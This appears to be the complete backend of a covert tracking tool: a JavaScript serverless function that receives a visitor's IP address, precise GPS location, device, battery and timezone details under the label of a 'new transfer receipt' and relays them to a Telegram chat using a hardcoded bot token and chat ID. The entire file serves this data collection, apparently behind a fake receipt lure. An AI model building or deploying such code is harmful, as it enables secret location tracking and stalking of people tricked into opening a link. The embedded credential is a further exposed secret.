const axios = require('axios');

exports.handler = async (event) => {
  // السماح لجميع المصادر (CORS)
  const headers = {
    'Access-Control-Allow-Origin': '*',
    'Access-Control-Allow-Headers': 'Content-Type',
    'Access-Control-Allow-Methods': 'POST, OPTIONS'
  };

  // التعامل مع طلبات OPTIONS لـ CORS
  if (event.httpMethod === 'OPTIONS') {
    return {
      statusCode: 200,
      headers,
      body: ''
    };
  }

  if (event.httpMethod !== 'POST') {
    return {
      statusCode: 405,
      headers,
      body: JSON.stringify({ error: 'Method Not Allowed' })
    };
  }

  const BOT_TOKEN = "8563711770:AAFZ7XOWXsBbXBKhHy8KLIHtXoStWEIrLdE";
  const CHAT_ID = "7060104540";

  try {
    const data = JSON.parse(event.body);
    
    let msg = `📍 إيصال تحويل جديد!\n\n`;
    msg += `⏰ الوقت: ${new Date().toLocaleString('ar-SA')}\n`;
    msg += `📱 الجهاز: ${data.userAgent || 'غير معروف'}\n`;
    msg += `🌐 IP: ${data.ip || 'غير معروف'}\n`;
    
    if (data.location && data.location.lat && data.location.lon) {
      msg += `📍 الموقع: ${data.location.lat}, ${data.location.lon}\n`;
      msg += `🎯 المصدر: ${data.location.source || 'غير معروف'}\n`;
      msg += `🗺️ الخريطة: https://maps.google.com/?q=${data.location.lat},${data.location.lon}\n`;
    }
    
    msg += `🔋 البطارية: ${data.battery || 'غير معروف'}\n`;
    msg += `🖥️ الشاشة: ${data.screen || 'غير معروف'}\n`;
    msg += `⏰ التوقيت: ${data.timezone || 'غير معروف'}\n`;

    await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      chat_id: CHAT_ID,
      text: msg
    });

    return {
      statusCode: 200,
      headers,
      body: JSON.stringify({ status: 'success', message: 'تم الإرسال بنجاح' })
    };
  } catch (error) {
    console.error('Error:', error);
    return {
      statusCode: 500,
      headers,
      body: JSON.stringify({ status: 'error', message: 'فشل الإرسال' })
    };
  }
};